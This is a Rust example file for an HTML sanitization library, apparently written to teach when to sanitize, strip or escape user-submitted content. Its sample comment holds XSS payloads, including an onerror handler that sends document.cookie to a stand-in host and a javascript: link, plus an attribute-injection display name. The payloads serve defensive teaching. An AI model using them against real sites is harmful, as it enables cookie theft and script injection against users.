//! Putting user submitted content on a page.
//!
//! Run with: cargo run --example render_user_html --features sanitize
//!
//! Three different jobs, three different functions. Picking the wrong one is
//! the usual way an XSS gets shipped.
//!
//! - sanitize_html: the user wrote HTML and you want to render it as HTML.
//! - strip_tags: you want the words only, for a preview line or a search
//!   index.
//! - escape_html: you have a plain string going into a page, and it must come
//!   out as the characters the user typed.
//!
//! None of them makes a URL safe. Check the scheme yourself before putting
//! user input in an href, or let sanitize_html do it inside a document.

use toxi_security::{escape_html, sanitize_html, strip_tags};

const COMMENT: &str = r#"<p>Great post! <b>Really</b> helpful.</p>
<img src=x onerror="fetch('https://evil.test/'+document.cookie)">
<a href="javascript:alert(1)">click me</a>
<a href="https://example.com/thanks">my blog</a>
<script>steal()</script>"#;

fn main() {
    println!("--- rendered as HTML ---");
    println!("{}", sanitize_html(COMMENT));

    println!("\n--- preview line ---");
    let text = strip_tags(COMMENT);
    println!("{}", text.split_whitespace().collect::<Vec<_>>().join(" "));

    println!("\n--- a plain value in an attribute ---");
    let display_name = r#"Bobby" onmouseover="alert(1)"#;
    println!(r#"<span title="{}">x</span>"#, escape_html(display_name));

    // what not to do, shown so it is recognisable in review
    println!("\n--- the same value unescaped, which is the bug ---");
    println!(r#"<span title="{display_name}">x</span>"#);
}
